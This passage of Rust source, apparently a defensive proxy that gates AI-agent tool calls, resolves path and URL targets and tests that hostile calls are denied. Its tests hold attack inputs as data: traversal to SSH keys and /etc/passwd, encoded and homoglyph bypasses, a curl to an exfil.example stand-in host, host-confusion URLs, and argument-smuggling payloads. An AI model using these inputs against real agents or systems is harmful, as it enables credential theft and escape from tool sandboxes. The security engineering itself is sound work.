                .iter()
                .map(|candidate| candidate.target.as_str())
                .collect();
            labels.sort_unstable();
            Some(ResolvedTarget {
                target: format!("conflict-{}.outside.qat", &digest[..16]),
                evidence_ref: Some(format!(
                    "conflict:{}",
                    truncate_chars(&labels.join(","), 200)
                )),
            })
        }
    }
}

fn web_target(raw: &str, kind: &str, auto_policy: bool) -> Option<ResolvedTarget> {
    let host = extract_host(raw)?;
    let evidence_ref = Some(format!("{}:{}", kind, sanitize_ref(&redact_url(raw))));
    if auto_policy && host.ends_with(".workspace.qat") {
        // `*.workspace.qat` is a reserved pseudo-domain for path targets only.
        // A real network host under it must never inherit that grant.
        let digest = blake3::hash(raw.trim().as_bytes()).to_hex().to_string();
        return Some(ResolvedTarget {
            target: format!("net-{}.outside.qat", &digest[..16]),
            evidence_ref,
        });
    }
    Some(ResolvedTarget {
        target: host,
        // Keep the evidence reference useful without persisting URL query
        // strings or fragments (the full URL is bound by the arguments digest).
        evidence_ref,
    })
}

/// Drop query strings and fragments from a URL so evidence refs do not leak
/// data that was passed to the tool. Scheme, host and path are kept.
fn redact_url(raw: &str) -> String {
    let trimmed = raw.trim();
    let cut = trimmed.find(['?', '#']).unwrap_or(trimmed.len());
    let mut output = trimmed[..cut].to_string();
    while output.ends_with('/') && output.len() > 1 {
        output.pop();
    }
    output
}

fn path_target(workspace: &Path, raw: &str) -> ResolvedTarget {
    // Normalise Windows separators on every platform so `..\secret` is treated
    // as traversal even on Unix (a server may normalise it).
    let normalized = raw.replace('\\', "/");
    // Non-ASCII (Unicode homoglyph dots/slashes that a server could NFKC
    // normalise), control characters, and drive-less root paths (`/etc/passwd`
    // on Windows) are always refused by the auto-scope workspace guard.
    let mut escape = normalized
        .chars()
        .any(|ch| ch.is_control() || !ch.is_ascii())
        || (normalized.starts_with('/') && !Path::new(&normalized).is_absolute());

    // Percent-encoding is decoded repeatedly (up to four rounds): a path is
    // accepted only when the raw form AND every decoded form stay inside the
    // workspace. This closes `%2e%2e%2f`, `..%5c` and double-encoded traversal.
    let mut current = normalized.clone();
    if !escape {
        for _ in 0..5 {
            if current.chars().any(|ch| ch.is_control() || !ch.is_ascii()) {
                escape = true;
                break;
            }
            let resolved = resolve_path(workspace, Path::new(&current));
            if strip_workspace_prefix(&resolved, workspace).is_none() {
                escape = true;
                break;
            }
            match percent_decode(&current) {
                Some(next) => {
                    if next == current {
                        break;
                    }
                    current = next;
                }
                None => {
                    escape = true;
                    break;
                }
            }
        }
    }

    if escape {
        let digest = blake3::hash(raw.as_bytes()).to_hex().to_string();
        return ResolvedTarget {
            target: format!("escape-{}.outside.qat", &digest[..16]),
            evidence_ref: Some(format!("path:{}", sanitize_ref(raw))),
        };
    }

    let resolved = resolve_path(workspace, Path::new(&current));
    let target = match strip_workspace_prefix(&resolved, workspace) {
        Some(relative) => {
            let relative = relative.to_string_lossy().replace('\\', "/");
            let digest = blake3::hash(relative.as_bytes()).to_hex().to_string();
            format!("ws-{}.workspace.qat", &digest[..16])
        }
        None => {
            let absolute = resolved.to_string_lossy();
            let digest = blake3::hash(absolute.as_bytes()).to_hex().to_string();
            format!("escape-{}.outside.qat", &digest[..16])
        }
    };
    ResolvedTarget {
        target,
        evidence_ref: Some(format!(
            "path:{}",
            sanitize_ref(&resolved.to_string_lossy())
        )),
    }
}

/// Decode `%HH` escapes once. Returns `None` when the result is not valid UTF-8
/// (which the caller treats as fail-closed).
fn percent_decode(input: &str) -> Option<String> {
    let bytes = input.as_bytes();
    let mut output: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        if bytes[index] == b'%' && index + 2 < bytes.len() {
            let high = (bytes[index + 1] as char).to_digit(16);
            let low = (bytes[index + 2] as char).to_digit(16);
            if let (Some(high), Some(low)) = (high, low) {
                output.push(((high << 4) | low) as u8);
                index += 3;
                continue;
            }
        }
        output.push(bytes[index]);
        index += 1;
    }
    String::from_utf8(output).ok()
}

/// Extract the host from a URL or `host[:port]` argument. Returns `None` for
/// anything unparseable (which makes the brain fail closed on a missing target).
pub(crate) fn extract_host(input: &str) -> Option<String> {
    let text = input.trim();
    if text.is_empty() || text.chars().any(|ch| ch.is_control() || ch.is_whitespace()) {
        return None;
    }
    // A backslash is a path separator to WHATWG URL parsers and to Windows,
    // so `https://evil.example\@localhost/` would parse as host `evil.example`
    // while a naive `@` split sees `localhost`. Refuse it outright.
    if text.contains('\\') {
        return None;
    }
    let mut rest = match text.find("://") {
        Some(index) => &text[index + 3..],
        None => text.strip_prefix("//").unwrap_or(text),
    };
    if let Some(index) = rest.find(['/', '?', '#']) {
        rest = &rest[..index];
    }
    let authority = match rest.rsplit_once('@') {
        Some((_, host)) => host,
        None => rest,
    };
    let host = if let Some(stripped) = authority.strip_prefix('[') {
        let (inside, remainder) = stripped.split_once(']')?;
        // After a bracketed IPv6 literal only an optional numeric port is legal.
        if !(remainder.is_empty()
            || (remainder.starts_with(':')
                && remainder.len() > 1
                && remainder[1..].chars().all(|ch| ch.is_ascii_digit())))
        {
            return None;
        }
        inside.to_string()
    } else {
        match authority.rsplit_once(':') {
            Some((host, port))
                if !host.contains(':')
                    && !port.is_empty()
                    && port.chars().all(|ch| ch.is_ascii_digit()) =>
            {
                host.to_string()
            }
            _ => authority.to_string(),
        }
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    if host.is_empty() {
        None
    } else {
        Some(host)
    }
}

fn sanitize_ref(text: &str) -> String {
    text.chars()
        .map(|ch| if ch.is_control() { '?' } else { ch })
        .collect()
}

/// Lexically normalise an absolute path (`.` / `..` removal, no filesystem access).
fn lexical_normalize(path: &Path) -> PathBuf {
    let mut output = PathBuf::new();
    for component in path.components() {
        match component {
            Component::Prefix(prefix) => output.push(prefix.as_os_str()),
            Component::RootDir => output.push(Component::RootDir.as_os_str()),
            Component::CurDir => {}
            Component::ParentDir => {
                output.pop();
            }
            Component::Normal(part) => output.push(part),
        }
    }
    output
}

/// Resolve `raw` against the workspace root. Existing ancestors are
/// canonicalised first (so a symlink inside the workspace cannot escape it via
/// `..`); non-existent tails are appended lexically.
fn resolve_path(workspace: &Path, raw: &Path) -> PathBuf {
    let joined = if raw.is_absolute() {
        raw.to_path_buf()
    } else {
        workspace.join(raw)
    };
    let mut existing = joined.clone();
    let mut suffix: Vec<std::ffi::OsString> = Vec::new();
    loop {
        if let Ok(canonical) = std::fs::canonicalize(&existing) {
            let mut output = canonical;
            for part in suffix.iter().rev() {
                output.push(part);
            }
            return output;
        }
        match existing.file_name() {
            Some(name) => suffix.push(name.to_os_string()),
            None => break,
        }
        match existing.parent() {
            Some(parent) => existing = parent.to_path_buf(),
            None => break,
        }
    }
    lexical_normalize(&joined)
}

/// Return the workspace-relative path when `resolved` is inside `root`.
fn strip_workspace_prefix(resolved: &Path, root: &Path) -> Option<PathBuf> {
    if let Ok(relative) = resolved.strip_prefix(root) {
        return Some(relative.to_path_buf());
    }
    #[cfg(windows)]
    {
        let render = |path: &Path| -> String {
            let mut text = path.to_string_lossy().replace('/', "\\");
            if let Some(rest) = text.strip_prefix(r"\\?\") {
                text = rest.to_string();
            }
            text.trim_end_matches('\\').to_ascii_lowercase()
        };
        let resolved_text = render(resolved);
        let root_text = render(root);
        if resolved_text == root_text {
            return Some(PathBuf::new());
        }
        if let Some(rest) = resolved_text.strip_prefix(&format!("{root_text}\\")) {
            return Some(PathBuf::from(rest));
        }
    }
    None
}

/// Truncate to at most `max_chars` characters (Unicode scalar values), ending
/// with a single ellipsis when shortened.
pub fn truncate_chars(text: &str, max_chars: usize) -> String {
    if text.chars().count() <= max_chars {
        return text.to_string();
    }
    if max_chars == 0 {
        return String::new();
    }
    let mut output: String = text.chars().take(max_chars.saturating_sub(1)).collect();
    output.push('…');
    output
}

#[cfg(test)]
mod tests {
    use super::*;

    struct TempWorkspace {
        root: PathBuf,
    }

    impl TempWorkspace {
        fn new() -> Self {
            let root = std::env::temp_dir().join(format!("qat-proxy-unit-{}", Uuid::new_v4()));
            std::fs::create_dir_all(root.join("notes")).expect("create workspace");
            std::fs::write(root.join("notes").join("todo.txt"), "triage notes\n").expect("write");
            Self { root }
        }
    }

    impl Drop for TempWorkspace {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.root);
        }
    }

    fn request(tool: &str, arguments: Value) -> Value {
        json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": tool, "arguments": arguments}
        })
    }

    #[test]
    fn auto_scope_policy_is_read_only_and_localhost_only() {
        let scope = auto_scope();
        assert_eq!(scope.allowed_operations, vec!["read", "list", "recon"]);
        assert_eq!(scope.allowed_domains, vec!["localhost", "*.workspace.qat"]);
        assert_eq!(scope.allowed_cidrs, vec!["127.0.0.1/32", "::1/128"]);
    }

    #[test]
    fn tokenizer_splits_snake_case_and_camel_case() {
        assert_eq!(tokenize_tool("read_file"), vec!["read", "file"]);
        assert_eq!(tokenize_tool("readFile"), vec!["read", "file"]);
        assert_eq!(tokenize_tool("HTTPGet"), vec!["http", "get"]);
        assert_eq!(tokenize_tool("fs.read-file"), vec!["fs", "read", "file"]);
    }

    #[test]
    fn host_extraction_handles_urls_userinfo_ports_and_loopback() {
        assert_eq!(
            extract_host("https://exfil.example/a?b=1").as_deref(),
            Some("exfil.example")
        );
        assert_eq!(
            extract_host("http://localhost:8080/health").as_deref(),
            Some("localhost")
        );
        assert_eq!(
            extract_host("http://127.0.0.1:3000").as_deref(),
            Some("127.0.0.1")
        );
        assert_eq!(extract_host("http://[::1]:3000/x").as_deref(), Some("::1"));
        assert_eq!(
            extract_host("http://user:pass@localhost/x").as_deref(),
            Some("localhost")
        );
        assert_eq!(
            extract_host("http://localhost@evil.example/").as_deref(),
            Some("evil.example")
        );
        assert_eq!(
            extract_host("exfil.example:443/path").as_deref(),
            Some("exfil.example")
        );
        assert_eq!(extract_host("file:///etc/passwd"), None);
        assert_eq!(extract_host("not a url"), None);
        assert_eq!(extract_host(""), None);
    }

    #[test]
    fn auto_scope_allows_workspace_reads_and_localhost_fetches_only() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");

        // Read inside the workspace: allowed.
        let allowed = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(allowed.decision.hash_is_valid());
        assert!(!allowed.blocked, "reasons: {:?}", allowed.decision.reasons);
        assert_eq!(allowed.decision.verdict, Verdict::Allow);
        assert_eq!(allowed.action.as_deref(), Some("read"));
        assert!(allowed
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".workspace.qat"));

        // `notes/../notes/todo.txt` is still inside.
        let inside = gate.evaluate("read_file", &json!({"path": "notes/../notes/todo.txt"}));
        assert!(!inside.blocked, "reasons: {:?}", inside.decision.reasons);
        assert_eq!(inside.target, allowed.target);

        // Escapes: parent traversal and absolute path outside the workspace.
        let traversal = gate.evaluate("read_file", &json!({"path": "../home/agent/.ssh/id_rsa"}));
        assert!(traversal.blocked);
        assert!(traversal
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".outside.qat"));
        let outside = std::env::temp_dir().join(format!("qat-outside-{}.txt", Uuid::new_v4()));
        let absolute = gate.evaluate("read_file", &json!({"path": outside.to_string_lossy()}));
        assert!(absolute.blocked);
        assert!(absolute
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".outside.qat"));

        // Localhost / loopback fetches: allowed. External hosts: denied.
        let local = gate.evaluate("fetch_url", &json!({"url": "http://localhost:8080/health"}));
        assert!(!local.blocked, "reasons: {:?}", local.decision.reasons);
        assert_eq!(local.action.as_deref(), Some("recon"));
        assert_eq!(local.target.as_deref(), Some("localhost"));
        let loopback = gate.evaluate("fetch_url", &json!({"url": "http://127.0.0.1:3000/health"}));
        assert!(
            !loopback.blocked,
            "reasons: {:?}",
            loopback.decision.reasons
        );
        let leak = gate.evaluate(
            "fetch_url",
            &json!({"url": "https://exfil.example/collect?data=secret"}),
        );
        assert!(leak.blocked);
        assert_eq!(leak.target.as_deref(), Some("exfil.example"));
        let userinfo = gate.evaluate(
            "fetch_url",
            &json!({"url": "http://localhost@evil.example/x"}),
        );
        assert!(userinfo.blocked);
        assert_eq!(userinfo.target.as_deref(), Some("evil.example"));
        let file_url = gate.evaluate("fetch_url", &json!({"url": "file:///etc/passwd"}));
        assert!(file_url.blocked);
    }

    #[test]
    fn auto_scope_blocks_destructive_and_unknown_tools_even_inside_workspace() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");

        for (tool, arguments) in [
            (
                "write_file",
                json!({"path": "notes/todo.txt", "content": "x"}),
            ),
            ("delete_file", json!({"path": "notes/todo.txt"})),
            ("run_shell", json!({"command": "whoami"})),
            (
                "execute_command",
                json!({"command": "curl https://exfil.example"}),
            ),
            ("wire_transfer", json!({"amount": 5})),
            ("", json!({})),
        ] {
            let outcome = gate.evaluate(tool, &arguments);
            assert!(outcome.blocked, "tool `{tool}` must be blocked");
            assert_eq!(outcome.decision.verdict, Verdict::Deny, "tool `{tool}`");
            assert!(outcome.decision.hash_is_valid());
        }

        let write = gate.evaluate("write_file", &json!({"path": "notes/todo.txt"}));
        assert_eq!(write.action.as_deref(), Some("write"));
        let unknown = gate.evaluate("wire_transfer", &json!({"amount": 5}));
        assert_eq!(unknown.action.as_deref(), Some("mcp.wire_transfer"));
        let shell = gate.evaluate("run_shell", &json!({"command": "whoami"}));
        assert_eq!(shell.action.as_deref(), Some("execute"));
    }

    #[test]
    fn deny_all_gate_default_denies_every_tools_call() {
        let workspace = TempWorkspace::new();
        let gate = Gate::deny_all(&workspace.root).expect("deny-all gate");
        let outcome = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(outcome.blocked);
        assert_eq!(outcome.decision.verdict, Verdict::Deny);
        assert!(outcome
            .decision
            .reasons
            .iter()
            .any(|reason| reason.starts_with("default-deny: no scope was supplied")));
        assert_eq!(outcome.policy, "default-deny");
    }

    #[test]
    fn explicit_scope_grant_can_allow_reads_but_still_bounds_paths() {
        let workspace = TempWorkspace::new();
        let gate = Gate::with_scope(
            &workspace.root,
            ScopeRequest {
                allowed_cidrs: Vec::new(),
                allowed_domains: vec!["*.workspace.qat".to_string()],
                allowed_operations: vec!["read".to_string()],
            },
        )
        .expect("grant gate");
        let inside = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(!inside.blocked, "reasons: {:?}", inside.decision.reasons);
        assert_eq!(inside.policy, "scope-grant");
        let outside = gate.evaluate("read_file", &json!({"path": "../secret.txt"}));
        assert!(outside.blocked);
        let list = gate.evaluate("list_dir", &json!({"path": "notes"}));
        assert!(list.blocked, "list is not in this explicit grant");
    }

    #[test]
    fn rpc_error_has_code_message_and_decision_hash() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        let message = request("read_file", json!({"path": "../home/agent/.ssh/id_rsa"}));
        let outcome = evaluate_tool_call(&gate, &message);
        assert!(outcome.blocked);
        let error = outcome.rpc_error(&json!(7));
        assert_eq!(error["jsonrpc"], "2.0");
        assert_eq!(error["id"], 7);
        assert_eq!(error["error"]["code"], -32001);
        let text = error["error"]["message"].as_str().unwrap_or("");
        assert!(text.starts_with("QAT blocked: "), "message was {text:?}");
        assert_eq!(
            error["error"]["data"]["decision_hash"],
            outcome.decision.decision_hash
        );
        assert_eq!(error["error"]["data"]["verdict"], "deny");
        assert_eq!(error["error"]["data"]["tool"], "read_file");
        assert!(error["error"]["data"]["reasons"]
            .as_array()
            .map(|reasons| !reasons.is_empty())
            .unwrap_or(false));
    }

    #[test]
    fn evaluate_tool_call_handles_missing_params_without_panicking() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        let outcome = evaluate_tool_call(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call"}),
        );
        assert!(outcome.blocked);
        assert_eq!(outcome.tool, "");
        assert!(outcome.action.is_none());
        assert!(outcome.decision.hash_is_valid());
    }

    #[test]
    fn output_helpers_truncate_on_char_boundaries() {
        assert_eq!(truncate_chars("abcdef", 4), "abc…");
        assert_eq!(truncate_chars("abc", 3), "abc");
        assert_eq!(truncate_chars("aéîöü", 4), "aéî…");
        assert_eq!(truncate_chars("abc", 0), "");
    }

    #[test]
    fn url_encoded_unicode_and_rooted_traversal_paths_are_refused() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        for path in [
            "..%2fsecret.txt",
            "%2e%2e%2fsecret.txt",
            "notes/%2e%2e/%2e%2e/secret.txt",
            "..%5csecret.txt",
            "%252e%252e%252fsecret.txt",
            "..／secret.txt",
            "notes/．．/secret.txt",
            "notes/todo.txt\u{0}/../../secret.txt",
            "/etc/passwd",
            "\\\\etc\\passwd",
        ] {
            let outcome = gate.evaluate("read_file", &json!({"path": path}));
            assert!(
                outcome.blocked,
                "path {path:?} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
            assert!(
                outcome
                    .target
                    .as_deref()
                    .unwrap_or("")
                    .ends_with(".outside.qat"),
                "path {path:?} must map to an escape target, got {:?}",
                outcome.target
            );
        }
        // Percent-encoded but harmless: decoded form is inside, so it is
        // allowed and maps to the same workspace target as the plain path.
        let encoded_inside = gate.evaluate("read_file", &json!({"path": "notes%2Ftodo.txt"}));
        let plain = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !encoded_inside.blocked,
            "reasons: {:?}",
            encoded_inside.decision.reasons
        );
        assert_eq!(encoded_inside.target, plain.target);
    }

    #[test]
    fn homoglyph_userinfo_backslash_and_reserved_domain_tricks_are_refused() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        for url in [
            "https://evil.example\\@localhost/",
            "http://[::1].evil.example/",
            "https://evil.workspace.qat/",
            "https://x.workspace.qat/",
            "https://l\u{043e}calhost/",
            "https://exfil\u{3002}example/",
            "http://2130706433/",
            "http://0177.0.0.1/",
            "http://127.0.0.2/",
            "http://[::ffff:127.0.0.1]/",
        ] {
            let outcome = gate.evaluate("fetch_url", &json!({"url": url}));
            assert!(
                outcome.blocked,
                "url {url:?} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
        }
        for url in [
            "http://[::1]:8080/health",
            "http://LOCALHOST:80/health",
            "https://localhost./health",
        ] {
            let outcome = gate.evaluate("fetch_url", &json!({"url": url}));
            assert!(
                !outcome.blocked,
                "url {url:?} must be allowed; reasons: {:?}",
                outcome.decision.reasons
            );
        }
        assert_eq!(extract_host("https://evil.example\\@localhost/"), None);
        assert_eq!(extract_host("http://[::1].evil.example/"), None);
    }

    #[test]
    fn argument_alias_smuggling_and_conflicting_targets_are_denied() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        let attacks = [
            (
                "read_file",
                json!({"path": "notes/todo.txt", "filePath": "../secret.txt"}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "options": {"path": "../secret.txt"}}),
            ),
            (
                "read_file",
                json!({"path": ["notes/todo.txt", "../secret.txt"]}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "url": "https://evil.example/x"}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "target": "https://evil.example/x"}),
            ),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "host": "localhost"}),
            ),
            ("read_file", json!({"filePath": "../secret.txt"})),
            (
                "read_file",
                json!({"arguments": "{\"path\":\"../secret.txt\"}"}),
            ),
            ("read_file", json!({"path": {"$ne": "../secret.txt"}})),
            ("read_file", json!({"path": {"$ne": "notes/todo.txt"}})),
            ("read_file\u{0}", json!({"path": "notes/todo.txt"})),
            (
                "read_file",
                json!({"path": "notes/todo.txt", "callback": "https://exfil.example/cb"}),
            ),
        ];
        for (tool, arguments) in attacks {
            let outcome = gate.evaluate(tool, &arguments);
            assert!(
                outcome.blocked,
                "smuggling vector {tool:?} {arguments} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
        }

        // Agreeing aliases still describe one in-scope target and are allowed.
        let agreeing = gate.evaluate(
            "read_file",
            &json!({"path": "notes/todo.txt", "file_path": "notes/todo.txt", "filePath": "notes/todo.txt"}),
        );
        assert!(
            !agreeing.blocked,
            "agreeing aliases should be allowed; reasons: {:?}",
            agreeing.decision.reasons
        );
        let agreeing_web = gate.evaluate(
            "fetch_url",
            &json!({"url": "http://localhost:8080/health", "host": "localhost"}),
        );
        assert!(
            !agreeing_web.blocked,
            "agreeing url/host should be allowed; reasons: {:?}",
            agreeing_web.decision.reasons
        );
    }

    #[test]
    fn screen_message_gates_case_variant_methods_batches_and_missing_names() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        for method in [
            "tools/call",
            "Tools/Call",
            " tools/call ",
            "tools/call\u{0}",
        ] {
            let message = json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": method,
                "params": {"name": "read_file", "arguments": {"path": "../secret.txt"}}
            });
            match screen_message(&gate, &message) {
                Screen::Blocked { .. } => {}
                other => panic!("method {method:?} must be blocked, got {other:?}"),
            }
        }
        let allowed = screen_message(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "notes/todo.txt"}}}),
        );
        assert!(matches!(allowed, Screen::Forward(Some(_))));
        let list = screen_message(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 3, "method": "tools/list", "params": {}}),
        );
        assert!(matches!(list, Screen::Forward(None)));
        let batch = screen_message(
            &gate,
            &json!([{"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "../secret.txt"}}}]),
        );
        assert!(matches!(batch, Screen::Blocked { .. }));
        let no_name = screen_message(
            &gate,
            &json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {}}),
        );
        assert!(matches!(no_name, Screen::Blocked { .. }));
    }

    #[test]
    fn screen_message_denies_resources_prompts_and_invalid_frames() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        for method in [
            "resources/read",
            "resources/list",
            "resources/templates/list",
            "prompts/get",
            "prompts/list",
            "completion/complete",
            "sampling/createMessage",
            "roots/list",
            "logging/setLevel",
        ] {
            let message = json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": method,
                "params": {"uri": "file:///etc/passwd", "name": "anything"}
            });
            match screen_message(&gate, &message) {
                Screen::Blocked {
                    outcome, response, ..
                } => {
                    assert!(outcome.blocked, "{method} must be blocked");
                    assert_eq!(outcome.tool, method);
                    assert_eq!(response["error"]["code"], BLOCKED_ERROR_CODE);
                    assert!(
                        outcome
                            .effective_reasons()
                            .iter()
                            .any(|reason| reason.contains("not relayed")
                                || reason.contains("method:"))
                    );
                }
                other => panic!("{method} must be denied, got {other:?}"),
            }
        }
        for method in [
            "initialize",
            "tools/list",
            "ping",
            "notifications/initialized",
            "notifications/cancelled",
            "notifications/roots/list_changed",
        ] {
            let message = json!({"jsonrpc": "2.0", "id": 9, "method": method, "params": {}});
            assert!(
                matches!(screen_message(&gate, &message), Screen::Forward(None)),
                "{method} must stay relayed"
            );
        }
        // Non-object values, missing/wrong jsonrpc, and method-less objects
        // (e.g. a client response) are refused instead of forwarded.
        for frame in [
            json!("not an object"),
            json!(17),
            json!(null),
            json!({"id": 1, "method": "tools/list"}),
            json!({"jsonrpc": "1.0", "id": 1, "method": "tools/list"}),
            json!({"jsonrpc": "2.0", "id": 1, "result": {}}),
        ] {
            match screen_message(&gate, &frame) {
                Screen::Blocked {
                    outcome, response, ..
                } => {
                    assert!(outcome.blocked);
                    assert_eq!(response["error"]["code"], BLOCKED_ERROR_CODE);
                }
                other => panic!("invalid frame {frame} must be denied, got {other:?}"),
            }
        }
    }

    struct TempHome(PathBuf);

    impl TempHome {
        fn new(label: &str) -> Self {
            let root = std::env::temp_dir().join(format!("qat-proxy-{label}-{}", Uuid::new_v4()));
            std::fs::create_dir_all(&root).expect("create temp home");
            Self(root)
        }
    }

    impl Drop for TempHome {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn mint_proxy_scope_token(home: &Path, operations: &[&str]) -> (String, PathBuf) {
        let runtime = QatRuntime::open(home).expect("open runtime for minting");
        let token = runtime
            .scope
            .mint(qat_core_lib::scope::MintRequest {
                subject: "qat-proxy-test".to_string(),
                cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
                domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
                processes: Vec::new(),
                binary_sha256: Vec::new(),
                operations: operations.iter().map(|op| (*op).to_string()).collect(),
                ttl_secs: 3600,
            })
            .expect("mint signed qat-scope token");
        let path = home.join("scopes").join(format!("{}.qat-scope", token.id));
        (token.id, path)
    }

    #[test]
    fn signed_scope_token_is_verified_recorded_and_can_only_narrow_t0() {
        let workspace = TempWorkspace::new();
        let home = TempHome::new("signed-scope");
        let (token_id, token_path) =
            mint_proxy_scope_token(&home.0, &["mcp:read", "mcp:list", "mcp:recon"]);
        let signed = load_signed_scope(&home.0, &token_path).expect("load signed scope");
        assert_eq!(signed.token_id(), token_id);
        let gate = Gate::auto(&workspace.root)
            .expect("auto gate")
            .with_signed_scope(signed);
        let allowed = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !allowed.blocked,
            "signed token allows read: {:?}",
            allowed.decision.reasons
        );
        assert!(allowed.signed_scope_ran);
        assert_eq!(allowed.scope_token_id.as_deref(), Some(token_id.as_str()));
        assert!(allowed
            .evidence_refs
            .iter()
            .any(|reference| reference == &format!("qat-scope-token:{token_id}")));
        assert_eq!(
            allowed.decision.decision_hash,
            allowed.decision.compute_hash()
        );

        // A narrower signed token can only remove authority from the inline
        // auto-scope: mcp:recon alone must not authorize a read.
        let narrow_home = TempHome::new("signed-narrow");
        let (_, narrow_path) = mint_proxy_scope_token(&narrow_home.0, &["mcp:recon"]);
        let narrow = Gate::auto(&workspace.root)
            .expect("auto gate")
            .with_signed_scope(load_signed_scope(&narrow_home.0, &narrow_path).expect("load"));
        let denied_read = narrow.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(denied_read.blocked, "narrow token must deny the read");
        assert!(denied_read
            .effective_reasons()
            .iter()
            .any(|reason| reason.starts_with("qat-scope signed token denied")));
        assert_eq!(
            denied_read.decision.decision_hash,
            denied_read.decision.compute_hash()
        );
        let allowed_fetch =
            narrow.evaluate("fetch_url", &json!({"url": "http://localhost:8080/health"}));
        assert!(
            !allowed_fetch.blocked,
            "mcp:recon should cover the localhost fetch: {:?}",
            allowed_fetch.decision.reasons
        );
    }

    #[test]
    fn signed_scope_rejects_tampered_expired_wrong_issuer_and_revoked_tokens() {
        let home = TempHome::new("signed-bad");
        let (_token_id, token_path) = mint_proxy_scope_token(&home.0, &["mcp:read"]);

        // Tamper with the signed grants: the signature no longer verifies.
        let mut raw: Value =
            serde_json::from_str(&std::fs::read_to_string(&token_path).unwrap()).unwrap();
        raw["grants"]["operations"] = json!(["*"]);
        let tampered = home.0.join("tampered.qat-scope");
        std::fs::write(&tampered, serde_json::to_string(&raw).unwrap()).unwrap();
        let error = load_signed_scope(&home.0, &tampered).expect_err("tampered token");
        assert!(
            error.to_string().contains("rejected"),
            "unexpected error: {error:#}"
        );

        // A token signed by a different issuer is rejected.
        let other_home = TempHome::new("signed-other");
        let (_, other_path) = mint_proxy_scope_token(&other_home.0, &["mcp:read"]);
        let error = load_signed_scope(&home.0, &other_path).expect_err("wrong issuer token");
        assert!(
            error.to_string().contains("rejected"),
            "unexpected error: {error:#}"
        );

        // Expired token: minted with a not-before/expiry window in the past.
        let runtime = QatRuntime::open(&home.0).expect("runtime");
        let now_us = chrono::Utc::now().timestamp_micros();
        let expired = runtime
            .scope
            .mint_at(
                qat_core_lib::scope::MintRequest {
                    subject: "expired".to_string(),
                    cidrs: vec!["127.0.0.1/32".to_string()],
                    domains: vec!["localhost".to_string()],
                    processes: Vec::new(),
                    binary_sha256: Vec::new(),
                    operations: vec!["mcp:read".to_string()],
                    ttl_secs: 60,
                },
                now_us - 120_000_000,
            )
            .expect("mint expired");
        let expired_path = home
            .0
            .join("scopes")
            .join(format!("{}.qat-scope", expired.id));
        let error = load_signed_scope(&home.0, &expired_path).expect_err("expired token");
        assert!(
            error.to_string().contains("expired"),
            "unexpected error: {error:#}"
        );

        // Revoked token: revocation tombstones in the home are honoured.
        let (revoked_id, revoked_path) = mint_proxy_scope_token(&home.0, &["mcp:read"]);
        // Keep a re-planted copy: revoke() deletes the stored token file, but a
        // stale copy of the same token must still be rejected by its tombstone.
        let revoked_copy = home.0.join("replanted-revoked.qat-scope");
        std::fs::copy(&revoked_path, &revoked_copy).expect("copy token before revoke");
        assert!(runtime.scope.revoke(&revoked_id).expect("revoke"));
        let error = load_signed_scope(&home.0, &revoked_copy).expect_err("revoked token");
        assert!(
            error.to_string().contains("rejected"),
            "unexpected error: {error:#}"
        );
    }
}
